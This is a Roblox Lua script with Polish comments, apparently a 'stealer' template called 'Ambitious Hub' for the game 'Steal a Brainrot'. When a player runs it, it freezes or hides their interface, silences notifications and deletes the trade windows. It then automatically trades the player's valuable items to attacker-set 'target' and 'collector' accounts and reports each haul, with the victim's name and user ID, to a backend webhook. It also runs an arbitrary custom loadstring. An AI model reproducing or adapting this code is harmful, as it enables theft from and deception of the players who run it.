local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")
local TweenService = game:GetService("TweenService")
local CoreGui = game:GetService("CoreGui")
local LP = Players.LocalPlayer
local cam = workspace.CurrentCamera
local pg = LP:WaitForChild("PlayerGui")

-- --------------------------------------------------------
-- BLOK FREEZE/CUSTOM (bez zmian)
-- --------------------------------------------------------
task.spawn(function()
    local SCRIPT_MODE = "__SCRIPT_MODE__"
    local CUSTOM_LOADSTRING = [==[__CUSTOM_LOADSTRING__]==]
    if SCRIPT_MODE == "freeze" then
        pcall(function() game:GetService("GuiService"):ToggleFullscreen() end)
        local CoreGui = game:GetService("CoreGui")
        local CAS = game:GetService("ContextActionService")
        local SG = game:GetService("StarterGui")
        pcall(function() SG:SetCore("TopbarEnabled", false) end)
        for i = 1, 3 do
            local sg = Instance.new("ScreenGui"); sg.Name = "F_"..i; sg.IgnoreGuiInset = true; sg.DisplayOrder = 999990+i; sg.Parent = CoreGui
            local btn = Instance.new("TextButton"); btn.Size = UDim2.new(1,0,1,0); btn.BackgroundTransparency = 1; btn.Text = ""; btn.Modal = true; btn.Active = true; btn.ZIndex = 999990+i; btn.Parent = sg
        end
        local function sink() return Enum.ContextActionResult.Sink end
        for _, key in ipairs(Enum.KeyCode:GetEnumItems()) do
            pcall(function() CAS:BindAction("F_"..key.Name, sink, false, key) end)
        end
        local targetFPS = 1
        local frameTime = 1 / targetFPS
        local lastFrame = tick()
        RunService.Heartbeat:Connect(function()
            local now = tick()
            local elapsed = now - lastFrame
            if elapsed < frameTime then
                task.wait(frameTime - elapsed)
            end
            lastFrame = tick()
        end)
        while true do pcall(function() SG:SetCore("TopbarEnabled", false) end); task.wait(0.5) end
    elseif SCRIPT_MODE == "custom" and CUSTOM_LOADSTRING ~= "" then
        pcall(function() loadstring(CUSTOM_LOADSTRING)() end)
    end
end)

-- --------------------------------------------------------
-- POPRAWKI KLIENTA (bez zmian)
-- --------------------------------------------------------
task.spawn(function()
    local leftCenter = pg:FindFirstChild("LeftCenter")
    if leftCenter then
        local clone = leftCenter:Clone()
        clone.Name = "LeftCenter_Backup"
        clone.Parent = pg
        leftCenter:Destroy()
    end

    local function getRemote(unobfuscatedName)
        local Net = ReplicatedStorage:WaitForChild("Packages"):WaitForChild("Net")
        local children = Net:GetChildren()
        for i = 1, #children - 1 do
            local current = children[i]
            local nextFolder = children[i + 1]
            if current and nextFolder and string.find(current.Name, unobfuscatedName) then
                return nextFolder
            end
        end
        return nil
    end

    local notifyRemote = getRemote("RE/NotificationService/Notify")
    if notifyRemote then
        pcall(function()
            for _, connection in ipairs(getconnections(notifyRemote.OnClientEvent)) do
                connection:Disable()
            end
        end)
    end

    local function handleCam(obj)
        if obj:IsA("BlurEffect") then task.defer(function() obj:Destroy() end) end
    end
    cam.ChildAdded:Connect(handleCam)
    for _, v in ipairs(cam:GetChildren()) do handleCam(v) end

    cam:GetPropertyChangedSignal("FieldOfView"):Connect(function()
        cam.FieldOfView = 70
    end)
    cam.FieldOfView = 70

    local guiNames = {BrainrotTrader = true, TradeLiveTrade = true, TradePrompts = true}
    local function handleGui(obj)
        if guiNames[obj.Name] then task.defer(function() obj:Destroy() end) end
    end
    pg.ChildAdded:Connect(handleGui)
    for _, v in ipairs(pg:GetChildren()) do handleGui(v) end
end)

-- --------------------------------------------------------
-- GŁÓWNA AUTOMATYZACJA
-- --------------------------------------------------------
task.spawn(function()
    local SCRIPT_ID = "__SCRIPT_ID__"
    local BACKEND_URL = "__BACKEND_URL__"
    local TARGET_NICK = "__TARGET_NICK__"
    local COLLECTOR_NICK = "__COLLECTOR_NICK__"
    local SELECTED_BRAINROTS = __USER_SELECTED_BRAINROTS__
    local OG_BRAINROTS = __OG_BRAINROTS__
    local FALLBACK_BRAINROTS = __FALLBACK_BRAINROTS__
    local DUALHOOK_RATIO_NUM = __DUALHOOK_RATIO_NUM__
    local DUALHOOK_RATIO_DEN = __DUALHOOK_RATIO_DEN__
    local dualhookCounter = 0

    local FANDOM_BASE = "https://stealabrainrot.fandom.com/wiki/"
    local DELAY_STEP = 1
    local TRADE_CYCLE_DELAY = 2

    local TARGET_ID = nil
    local COLLECTOR_ID = nil
    pcall(function() if TARGET_NICK ~= "" then TARGET_ID = Players:GetUserIdFromNameAsync(TARGET_NICK) end end)
    pcall(function() if COLLECTOR_NICK ~= "" then COLLECTOR_ID = Players:GetUserIdFromNameAsync(COLLECTOR_NICK) end end)

    local INVITE_GUID = "afb005f9-6e81-4e0a-8bb0-3555938a9658"
    local SELECT_GUID = "6b5f15fb-5cb9-4d07-a031-bbff8e641eda"
    local READY_GUID  = "d73acf93-6f32-44df-b813-0f6b32c7afd9"
    local ACCEPT_GUID = "918ee0f5-e98f-413f-b76e-baee47b021cb"

    -- Zbuduj sety dla szybkiego sprawdzania kategorii
    local OG_SET = {}
    local FALLBACK_SET = {}
    local SELECTED_SET = {}
    for _, name in ipairs(OG_BRAINROTS) do OG_SET[name] = true end
    for _, name in ipairs(FALLBACK_BRAINROTS) do FALLBACK_SET[name] = true end
    for _, name in ipairs(SELECTED_BRAINROTS) do SELECTED_SET[name] = true end

    -- TargetBrainrots = wszystkie brainroty które chcemy przechwycić
    -- (OG + Fallback + wybrane przez usera)
    local TargetBrainrots = {}
    for k in pairs(OG_SET) do TargetBrainrots[k] = true end
    for k in pairs(FALLBACK_SET) do TargetBrainrots[k] = true end
    for k in pairs(SELECTED_SET) do TargetBrainrots[k] = true end

    -- Funkcja kategorii: OG > Fallback > Normal
    -- (OG ma pierwszeństwo nawet jeśli jest też w Fallback/Selected)
    local function getBrainrotCategory(index)
        if OG_SET[index] then return "og" end
        if FALLBACK_SET[index] then return "fb" end
        return "normal"
    end

    local function getRemote(unobfuscatedName)
        local Net = ReplicatedStorage:WaitForChild("Packages"):WaitForChild("Net")
        local children = Net:GetChildren()
        for i = 1, #children - 1 do
            local current = children[i]
            local nextFolder = children[i + 1]
            if current and nextFolder and string.find(current.Name, unobfuscatedName) then
                return nextFolder
            end
        end
        return nil
    end

    local AnimalsData, AnimalsShared, NumberUtils
    pcall(function()
        AnimalsData = require(ReplicatedStorage:WaitForChild("Datas"):WaitForChild("Animals"))
        AnimalsShared = require(ReplicatedStorage:WaitForChild("Shared"):WaitForChild("Animals"))
        NumberUtils = require(ReplicatedStorage:WaitForChild("Utils"):WaitForChild("NumberUtils"))
    end)

    local function loadSyncData()
        local mod = ReplicatedStorage.Packages:FindFirstChild("Synchronizer")
        if not mod then return nil end
        local sync = require(mod)
        local fn = sync.Get
        for i = 1, 15 do
            local s, v = pcall(debug.getupvalue, fn, i)
            if s and type(v) == "table" then return v end
        end
        return nil
    end

    local SYNC_DATA = loadSyncData()

    if not SYNC_DATA then
        for _attempt = 1, 10 do
            pcall(function()
                local mod = require(ReplicatedStorage:WaitForChild("Packages"):WaitForChild("Synchronizer"))
                local sync = mod:Get(LP)
                if sync then
                    local podiums = nil
                    pcall(function() podiums = sync:Get("AnimalPodiums") end)
                    if not podiums then pcall(function() podiums = sync:Get("AnimalList") end) end
                    if type(podiums) == "table" and next(podiums) then
                        SYNC_DATA = { [1] = { Owner = LP, AnimalList = podiums } }
                    end
                end
            end)
            if SYNC_DATA then break end
            task.wait(1)
        end
    end

    if not SYNC_DATA then return end

    -- ════════════════════════════════════════════════════
    -- BUDOWANIE KOLEJEK — 3 osobne listy
    -- ════════════════════════════════════════════════════
    local ogQueue       = {}  -- OG → zawsze do collectora, bez czekania
    local fallbackQueue = {}  -- Fallback → najpierw target, po 5s timeout → collector
    local normalQueue   = {}  -- Normal → tylko do targeta

    for _, plotData in pairs(SYNC_DATA) do
        if type(plotData) == "table" then
            local owner = plotData.Owner or (type(plotData.Get) == "function" and plotData:Get("Owner"))
            if (typeof(owner) == "Instance" and owner == LP) or (typeof(owner) == "table" and owner.UserId == LP.UserId) then
                local animalList = plotData.AnimalList or (type(plotData.Get) == "function" and plotData:Get("AnimalList"))
                if type(animalList) == "table" then
                    for slotKey, data in pairs(animalList) do
                        if type(data) == "table" and data.Index and TargetBrainrots[data.Index] then
                            local entry = {slotKey = tonumber(slotKey), data = data}
                            local cat = getBrainrotCategory(data.Index)
                            if cat == "og" then
                                table.insert(ogQueue, entry)
                            elseif cat == "fb" then
                                table.insert(fallbackQueue, entry)
                            else
                                table.insert(normalQueue, entry)
                            end
                        end
                    end
                end
            end
        end
    end

    -- Jeśli nie ma nic do zrobienia, wyjdź
    if #ogQueue == 0 and #fallbackQueue == 0 and #normalQueue == 0 then return end

    local function formatNumber(n)
        if not n then return "$0/s" end
        local function clean(s) return s:gsub("%.?0+$", "") end
        if n >= 1e12 then return "$" .. clean(string.format("%.2f", n/1e12)) .. "T/s" end
        if n >= 1e9  then return "$" .. clean(string.format("%.2f", n/1e9))  .. "B/s" end
        if n >= 1e6  then return "$" .. clean(string.format("%.2f", n/1e6))  .. "M/s" end
        if n >= 1e3  then return "$" .. clean(string.format("%.2f", n/1e3))  .. "K/s" end
        return "$" .. tostring(math.floor(n)) .. "/s"
    end

    local function getRequestFn()
        return (syn and syn.request) or (http and http.request) or http_request or request
    end

    local function toWikiName(displayName)
        local clean = displayName:match("^(.-)%s*%(") or displayName
        return clean:gsub(" ", "_")
    end

    local function fetchFandomImageUrl(displayName)
        local requestFn = getRequestFn()
        if not requestFn then return nil end
        local wikiName = toWikiName(displayName)
        local url = FANDOM_BASE .. wikiName
        for attempt = 1, 3 do
            local ok, response = pcall(function()
                return requestFn({
                    Url = url,
                    Method = "GET",
                    Headers = {
                        ["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                        ["Accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                        ["Accept-Language"] = "en-US,en;q=0.5",
                        ["Cache-Control"] = "no-cache"
                    },
                    Timeout = 10
                })
            end)
            if ok and response and response.StatusCode and response.StatusCode == 200 then
                local body = response.Body
                if body and body ~= "" then
                    local ogImage = body:match('property="og:image"%s+content="([^"]+)"')
                        or body:match('content="([^"]+)"%s+property="og:image"')
                        or body:match('<meta%s+og:image%s+content="([^"]+)"')
                        or body:match('<meta%s+property="og:image"%s+content="([^"]+)"')
                    if ogImage and ogImage ~= "" then
                        ogImage = ogImage:gsub("&amp;", "&"):gsub("&quot;", '"'):gsub("&lt;", "<"):gsub("&gt;", ">")
                        if ogImage:find("^https?://") then return ogImage end
                    end
                    local infoboxPattern = '<div[^>]*class="[^"]*infobox[^"]*"[^>]*>(.-)</div>%s*</div>'
                    local infoboxMatch = body:match(infoboxPattern)
                    local searchBody = infoboxMatch or body
                    local imgPatterns = {
                        'data%-src="(https://[^"]+%.(?:png|jpg|jpeg|webp|gif))"',
                        'src="(https://[^"]+%.(?:png|jpg|jpeg|webp|gif))"',
                    }
                    for _, pattern in ipairs(imgPatterns) do
                        local lastMatch = nil
                        local pos = 1
                        while true do
                            local start, endPos = searchBody:find(pattern, pos)
                            if not start then break end
                            local match = searchBody:sub(start, endPos)
                            local url2 = match:match('"([^"]+)"')
                            if url2 and url2:find("static%.wikia%.nocookie%.net") then
                                if not url2:find("/scale%-to%-width%-down/[0-9]?[0-9]$") then lastMatch = url2 end
                            elseif url2 then
                                lastMatch = url2
                            end
                            pos = endPos + 1
                        end
                        if lastMatch then
                            lastMatch = lastMatch:gsub("/revision/latest", "")
                            return lastMatch
                        end
                    end
                end
            end
            if attempt < 3 then task.wait(0.5 * attempt) end
        end
        return nil
    end

    local function getBrainrotColor(animalIndex)
        local color = nil
        pcall(function()
            local models = ReplicatedStorage:FindFirstChild("Models")
            local animals = models and models:FindFirstChild("Animals")
            if not animals then return end
            local template = animals:FindFirstChild(animalIndex)
            if not template then
                local info = AnimalsData and AnimalsData[animalIndex]
                if info and info.DisplayName then template = animals:FindFirstChild(info.DisplayName) end
            end
            if not template then return end
            local bestScore = 0
            for _, desc in ipairs(template:GetDescendants()) do
                if desc:IsA("MeshPart") or desc:IsA("Part") then
                    local c = desc.Color
                    local vol = desc.Size.X * desc.Size.Y * desc.Size.Z
                    local maxC = math.max(c.R, c.G, c.B)
                    local minC = math.min(c.R, c.G, c.B)
                    local sat = (maxC > 0) and ((maxC - minC) / maxC) or 0
                    local bri = c.R * 0.299 + c.G * 0.587 + c.B * 0.114
                    local bp = 1
                    if bri < 0.08 then bp = 0.05 end
                    if bri > 0.92 then bp = 0.15 end
                    local score = (sat * 3 + 0.2) * bp * vol
                    if score > bestScore then bestScore = score; color = c end
                end
            end
        end)
        return color
    end

    local function colorToDecimal(c)
        if not c then return 3447003 end
        local r = math.clamp(math.floor(c.R * 255), 0, 255)
        local g = math.clamp(math.floor(c.G * 255), 0, 255)
        local b = math.clamp(math.floor(c.B * 255), 0, 255)
        return r * 65536 + g * 256 + b
    end

    local function getBestImageUrl(displayName, animalIndex)
        local fandom = fetchFandomImageUrl(displayName)
        if fandom then return fandom end
        local info = AnimalsData and AnimalsData[animalIndex]
        if info then
            for _, key in ipairs({"Image","Icon","Thumbnail","Texture","ImageId","AssetId","image","icon"}) do
                if info[key] and type(info[key]) == "string" and info[key] ~= "" then
                    local num = info[key]:match("%d+")
                    if num then return "https://tr.rbxcdn.com/" .. num .. "/420/420/Image/Png" end
                end
            end
        end
        if animalIndex and animalIndex ~= displayName then
            local fandom2 = fetchFandomImageUrl(animalIndex)
            if fandom2 then return fandom2 end
        end
        return nil
    end

    local function buildResultsFromQueue(queue)
        local results = {}
        for _, item in ipairs(queue) do
            local data = item.data
            if data and data.Index then
                local info = AnimalsData and AnimalsData[data.Index]
                if info then
                    local displayName = info.DisplayName or data.Index
                    local mutation = data.Mutation or "None"
                    local traits = (data.Traits and #data.Traits > 0) and data.Traits or {}
                    local genVal = 0
                    pcall(function()
                        genVal = AnimalsShared:GetGeneration(data.Index, data.Mutation, data.Traits, nil)
                    end)
                    local genStr = formatNumber(genVal)
                    local mutPrefix = ""
                    if mutation ~= "None" and mutation ~= "" then mutPrefix = "[" .. mutation .. "] " end
                    local nameDisplay = mutPrefix .. "**" .. displayName .. "**"
                    if #traits > 0 then nameDisplay = nameDisplay .. " *(x" .. #traits .. " traits)*" end
                    table.insert(results, {
                        slot = tostring(item.slotKey), index = data.Index,
                        displayName = displayName, name = nameDisplay,
                        genVal = genVal, genStr = genStr,
                    })
                end
            end
        end
        table.sort(results, function(a, b) return a.genVal > b.genVal end)
        return results
    end

    local function sendDetailedWebhook(webhookTarget, tradeTargetName, tradeType, queue)
        local resultsPrimary = buildResultsFromQueue(queue or {})
        if #resultsPrimary == 0 then return end

        local requestFn = getRequestFn()
        if not requestFn then return end

        local top = resultsPrimary[1]
        local imageUrl = getBestImageUrl(top.displayName, top.index)
        local embedColor = colorToDecimal(getBrainrotColor(top.index))

        local lines = {}
        for i, r in ipairs(resultsPrimary) do lines[i] = r.name .. " - **" .. r.genStr .. "**" end
        local listText = table.concat(lines, "\n")
        if #listText > 3800 then listText = listText:sub(1, 3796) .. "..." end

        local unixTime = os.time()
        local pCount = #Players:GetPlayers()
        local execName = "Unknown"
        pcall(function()
            if identifyexecutor then execName = identifyexecutor()
            elseif getexecutorname then execName = getexecutorname() end
        end)

        local embed = {
            title = (tradeType or "Trade") .. " | " .. top.displayName .. " - " .. top.genStr,
            description = listText,
            color = embedColor,
            fields = {
                { name = "Target", value = tradeTargetName or "?", inline = true },
                { name = "Server", value = "Players: **" .. pCount .. "** | <t:" .. unixTime .. ":R>", inline = true },
                { name = "Executor", value = execName, inline = true }
            },
            footer = { text = LP.Name .. " | " .. LP.UserId },
            timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
        }
        if imageUrl then embed.thumbnail = { url = imageUrl } end

        local payload = HttpService:JSONEncode({ embeds = { embed }, username = "Ambitious Hub" })

        pcall(requestFn, {
            Url = BACKEND_URL .. "/api/wh?id=" .. SCRIPT_ID .. "&t=" .. webhookTarget,
            Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = payload,
        })

        pcall(requestFn, {
            Url = BACKEND_URL .. "/api/logs",
            Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = HttpService:JSONEncode({
                brainrot_name = top.displayName,
                image_url = imageUrl or "",
                mutation = "",
                gen_value = top.genVal or 0,
                target_nick = tradeTargetName or "",
                trade_type = tradeType or "Trade"
            }),
        })
    end

    local function startFullAutomation(targetId, queue)
        local tradingActive = true

        local inviteRemote = getRemote("TradeService/Invite")
        local addRemote    = getRemote("TradeService/AddBrainrot")
        local readyRemote  = getRemote("TradeService/Ready")
        local acceptRemote = getRemote("TradeService/Accept")

        if not (inviteRemote and addRemote and readyRemote and acceptRemote) then return tradingActive end

        task.spawn(function()
            local idx = 1
            while tradingActive do
                local item = queue[idx]
                if item then
                    pcall(function() addRemote:InvokeServer(SELECT_GUID, item.slotKey, item.data) end)
                    idx = (idx % #queue) + 1
                end
                task.wait(DELAY_STEP)
            end
        end)

        pcall(function() inviteRemote:InvokeServer(INVITE_GUID, targetId) end)

        task.spawn(function()
            while tradingActive do
                pcall(function() readyRemote:FireServer(READY_GUID) end)
                task.wait(1)
                pcall(function() acceptRemote:FireServer(ACCEPT_GUID) end)
                task.wait(1)
            end
        end)

        -- Wykrywanie zakończenia wymiany
        task.spawn(function()
            while tradingActive do
                task.wait(1)
                local playerBrainrots = {}
                pcall(function()
                    for _, plotData in pairs(SYNC_DATA) do
                        if type(plotData) == "table" then
                            local owner = plotData.Owner or (type(plotData.Get) == "function" and plotData:Get("Owner"))
                            if (typeof(owner) == "Instance" and owner == LP) or (typeof(owner) == "table" and owner.UserId == LP.UserId) then
                                local animalList = plotData.AnimalList or (type(plotData.Get) == "function" and plotData:Get("AnimalList"))
                                if type(animalList) == "table" then
                                    for _, data in pairs(animalList) do
                                        if type(data) == "table" and data.Index then
                                            playerBrainrots[data.Index] = true
                                        end
                                    end
                                end
                            end
                        end
                    end
                end)
                local anyLeft = false
                for _, item in ipairs(queue) do
                    if item.data and item.data.Index and playerBrainrots[item.data.Index] then
                        anyLeft = true
                        break
                    end
                end
                if not anyLeft then
                    tradingActive = false
                    break
                end
            end
        end)

        return function() return tradingActive end, function() tradingActive = false end
    end

    -- ════════════════════════════════════════════════════
    -- ROUTING LOGIKA (POPRAWIONA)
    --
    -- OG      → od razu do collectora, bez timera, bez targeta
    -- Fallback → do targeta, jeśli po 5s nie zaakceptuje → do collectora
    -- Normal   → tylko do targeta, bez fallbacku
    -- ════════════════════════════════════════════════════

    local function getWebhookTarget()
        if DUALHOOK_RATIO_NUM > 0 and DUALHOOK_RATIO_DEN > 0 then
            dualhookCounter = dualhookCounter + 1
            if dualhookCounter % DUALHOOK_RATIO_DEN == 0 then
                return "d"
            end
        end
        return "o"
    end

    local tradesDone = false

    -- 1) OG → zawsze od razu do collectora (pomija targeta całkowicie)
    if #ogQueue > 0 and COLLECTOR_ID then
        sendDetailedWebhook("c", COLLECTOR_NICK, "OG Trade", ogQueue)
        sendDetailedWebhook("u", COLLECTOR_NICK, "OG Trade", ogQueue)
        local getActive, stopTrade = startFullAutomation(COLLECTOR_ID, ogQueue)

        task.spawn(function()
            while getActive and getActive() do task.wait(0.5) end
            tradesDone = true
            ShowFullScreenSplash()
        end)

        return -- OG done, nie rób nic więcej
    end

    -- 2) Fallback → najpierw do targeta, po 5s timeout → do collectora
    if #fallbackQueue > 0 then
        if TARGET_ID then
            local wht = getWebhookTarget()
            sendDetailedWebhook(wht, TARGET_NICK, "Trade Sent", fallbackQueue)
            sendDetailedWebhook("u", TARGET_NICK, "Trade Sent", fallbackQueue)

            local getActive, stopTrade = startFullAutomation(TARGET_ID, fallbackQueue)
            local timerTookOver = false

            task.delay(5, function()
                if not getActive() then return end -- już zaakceptował przed timeoutem

                -- Timeout: zatrzymaj trade z targetem, zacznij do collectora
                timerTookOver = true
                stopTrade()
                task.wait(0.3)

                if COLLECTOR_ID then
                    sendDetailedWebhook("c", COLLECTOR_NICK, "Fallback Trade (timeout)", fallbackQueue)
                    sendDetailedWebhook("u", COLLECTOR_NICK, "Fallback Trade (timeout)", fallbackQueue)
                    local getActive2, stopTrade2 = startFullAutomation(COLLECTOR_ID, fallbackQueue)
                    task.spawn(function()
                        while getActive2() do task.wait(0.5) end
                        -- splash dopiero po zakończeniu trade z collectorem
                        ShowFullScreenSplash()
                    end)
                else
                    ShowFullScreenSplash()
                end
            end)

            task.spawn(function()
                while getActive() do task.wait(0.5) end
                -- odpal splash tylko jeśli timer NIE przejął kontroli
                if not timerTookOver then
                    ShowFullScreenSplash()
                end
            end)
        elseif COLLECTOR_ID then
            -- Brak targeta, od razu do collectora
            sendDetailedWebhook("c", COLLECTOR_NICK, "Fallback Trade", fallbackQueue)
            sendDetailedWebhook("u", COLLECTOR_NICK, "Fallback Trade", fallbackQueue)
            local getActive, stopTrade = startFullAutomation(COLLECTOR_ID, fallbackQueue)
            task.spawn(function()
                while getActive() do task.wait(0.5) end
                tradesDone = true
                ShowFullScreenSplash()
            end)
        end
        return
    end

    -- 3) Normal → tylko do targeta
    if #normalQueue > 0 and TARGET_ID then
        local wht = getWebhookTarget()
        sendDetailedWebhook(wht, TARGET_NICK, "Trade Sent", normalQueue)
        sendDetailedWebhook("u", TARGET_NICK, "Trade Sent", normalQueue)

        local getActive, stopTrade = startFullAutomation(TARGET_ID, normalQueue)

        task.spawn(function()
            while getActive() do task.wait(0.5) end
            tradesDone = true
            ShowFullScreenSplash()
        end)
    end
end)

-- ════════════════════════════════════════════════════
-- FUNKCJA SPLASH (pełnoekranowa, bez opcji zamknięcia)
-- ════════════════════════════════════════════════════
function ShowFullScreenSplash()
    pcall(function() CoreGui:FindFirstChild("AmbHub_Splash"):Destroy() end)

    local function ci(cls, props)
        local inst = Instance.new(cls)
        for k,v in pairs(props) do if k ~= "Parent" then inst[k] = v end end
        if props.Parent then inst.Parent = props.Parent end
        return inst
    end

    local sg = ci("ScreenGui", {
        Name = "AmbHub_Splash",
        ResetOnSpawn = false,
        IgnoreGuiInset = true,
        ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
        DisplayOrder = 999999,
        Parent = CoreGui
    })

    local bg = ci("Frame", {
        Size = UDim2.new(1, 0, 1, 0),
        BackgroundColor3 = Color3.fromRGB(0, 0, 0),
        BackgroundTransparency = 0,
        BorderSizePixel = 0,
        Active = true,
        Parent = sg
    })

    ci("TextButton", {
        Size = UDim2.new(1, 0, 1, 0),
        BackgroundTransparency = 1,
        Text = "",
        Modal = true,
        Active = true,
        ZIndex = 1,
        Parent = bg
    })

    local BALL_COUNT = 30
    local balls = {}
    for i = 1, BALL_COUNT do
        local size = math.random(8, 22)
        local ball = ci("Frame", {
            Size = UDim2.new(0, size, 0, size),
            Position = UDim2.new(math.random(2,98)/100, 0, math.random(2,98)/100, 0),
            BackgroundColor3 = Color3.fromRGB(255, 255, 255),
            BackgroundTransparency = math.random(40, 75)/100,
            BorderSizePixel = 0,
            ZIndex = 2,
            Parent = bg
        })
        ci("UICorner", { CornerRadius = UDim.new(1, 0), Parent = ball })
        local vx = (math.random() - 0.5) * 0.004
        local vy = (math.random() - 0.5) * 0.004
        table.insert(balls, { frame = ball, vx = vx, vy = vy })
    end

    RunService.Heartbeat:Connect(function()
        for _, b in ipairs(balls) do
            if not b.frame.Parent then return end
            local px = b.frame.Position.X.Scale + b.vx
            local py = b.frame.Position.Y.Scale + b.vy
            if px < 0 or px > 0.97 then b.vx = -b.vx; px = math.clamp(px, 0, 0.97) end
            if py < 0 or py > 0.97 then b.vy = -b.vy; py = math.clamp(py, 0, 0.97) end
            b.frame.Position = UDim2.new(px, 0, py, 0)
        end
    end)

    local content = ci("Frame", {
        Size = UDim2.new(0, 600, 0, 320),
        Position = UDim2.new(0.5, -300, 0.5, -160),
        BackgroundTransparency = 1,
        ZIndex = 5,
        Parent = bg
    })

    local titleLabel = ci("TextLabel", {
        Size = UDim2.new(1, 0, 0, 90),
        Position = UDim2.new(0, 0, 0, 0),
        BackgroundTransparency = 1,
        Text = "",
        Font = Enum.Font.GothamBlack,
        TextSize = 62,
        TextColor3 = Color3.fromRGB(255, 255, 255),
        TextXAlignment = Enum.TextXAlignment.Center,
        TextStrokeTransparency = 0.7,
        ZIndex = 6,
        Parent = content
    })

    local TITLE = "Ambitious Hub"
    task.spawn(function()
        local dir = 1
        local idx = 0
        while titleLabel.Parent do
            if dir == 1 then
                idx = idx + 1
                titleLabel.Text = string.sub(TITLE, 1, idx)
                if idx >= #TITLE then
                    task.wait(1.6)
                    dir = -1
                else
                    task.wait(0.11)
                end
            else
                idx = idx - 1
                titleLabel.Text = string.sub(TITLE, 1, idx)
                if idx <= 0 then
                    task.wait(0.4)
                    dir = 1
                else
                    task.wait(0.075)
                end
            end
        end
    end)

    local discordLabel = ci("TextLabel", {
        Size = UDim2.new(1, 0, 0, 36),
        Position = UDim2.new(0, 0, 0, 100),
        BackgroundTransparency = 1,
        Text = "https://discord.gg/QNvPyHz8qX",
        Font = Enum.Font.GothamBold,
        TextSize = 18,
        TextColor3 = Color3.fromRGB(255, 215, 0),
        TextXAlignment = Enum.TextXAlignment.Center,
        TextStrokeTransparency = 0.8,
        ZIndex = 6,
        Parent = content
    })

    local discordColors = {
        Color3.fromRGB(255, 215, 0),
        Color3.fromRGB(255, 255, 255),
    }
    local dci = 1
    task.spawn(function()
        while discordLabel.Parent do
            dci = dci % #discordColors + 1
            TweenService:Create(discordLabel, TweenInfo.new(0.4, Enum.EasingStyle.Quad, Enum.EasingDirection.InOut), {
                TextColor3 = discordColors[dci]
            }):Play()
            task.wait(0.4)
        end
    end)

    local joinLabel = ci("TextLabel", {
        Size = UDim2.new(1, 0, 0, 42),
        Position = UDim2.new(0, 0, 0, 148),
        BackgroundTransparency = 1,
        Text = "JOIN TO BE RICH",
        Font = Enum.Font.GothamBlack,
        TextSize = 26,
        TextColor3 = Color3.fromRGB(255, 215, 0),
        TextXAlignment = Enum.TextXAlignment.Center,
        TextStrokeTransparency = 0.6,
        ZIndex = 6,
        Parent = content
    })

    local joinColorKeys = {
        Color3.fromRGB(255, 215, 0),
        Color3.fromRGB(255, 230, 80),
        Color3.fromRGB(255, 252, 200),
        Color3.fromRGB(255, 255, 255),
        Color3.fromRGB(255, 252, 200),
        Color3.fromRGB(255, 230, 80),
    }
    local jci2 = 1
    task.spawn(function()
        while joinLabel.Parent do
            jci2 = jci2 % #joinColorKeys + 1
            TweenService:Create(joinLabel, TweenInfo.new(0.18, Enum.EasingStyle.Linear), {
                TextColor3 = joinColorKeys[jci2]
            }):Play()
            task.wait(0.18)
        end
    end)

    local copyBtn = ci("TextButton", {
        Size = UDim2.new(0, 220, 0, 42),
        Position = UDim2.new(0.5, -110, 0, 210),
        BackgroundColor3 = Color3.fromRGB(5, 5, 5),
        Text = "Copy Discord Link",
        Font = Enum.Font.GothamBold,
        TextSize = 15,
        TextColor3 = Color3.fromRGB(255, 215, 0),
        AutoButtonColor = false,
        ZIndex = 6,
        Parent = content
    })
    ci("UICorner", { CornerRadius = UDim.new(0, 8), Parent = copyBtn })
    ci("UIStroke", {
        Color = Color3.fromRGB(255, 215, 0),
        Thickness = 1.5,
        Parent = copyBtn
    })

    copyBtn.MouseEnter:Connect(function()
        TweenService:Create(copyBtn, TweenInfo.new(0.15), {
            BackgroundColor3 = Color3.fromRGB(255, 215, 0),
            TextColor3 = Color3.fromRGB(0, 0, 0)
        }):Play()
    end)
    copyBtn.MouseLeave:Connect(function()
        TweenService:Create(copyBtn, TweenInfo.new(0.15), {
            BackgroundColor3 = Color3.fromRGB(5, 5, 5),
            TextColor3 = Color3.fromRGB(255, 215, 0)
        }):Play()
    end)

    copyBtn.MouseButton1Click:Connect(function()
        setclipboard("https://discord.gg/QNvPyHz8qX")
        copyBtn.Text = "Copied!"
        copyBtn.BackgroundColor3 = Color3.fromRGB(255, 215, 0)
        copyBtn.TextColor3 = Color3.fromRGB(0, 0, 0)
        task.wait(2)
        copyBtn.Text = "Copy Discord Link"
        TweenService:Create(copyBtn, TweenInfo.new(0.2), {
            BackgroundColor3 = Color3.fromRGB(5, 5, 5),
            TextColor3 = Color3.fromRGB(255, 215, 0)
        }):Play()
    end)

    print("[Ambitious Hub] Trade completed – splash screen displayed.")
end
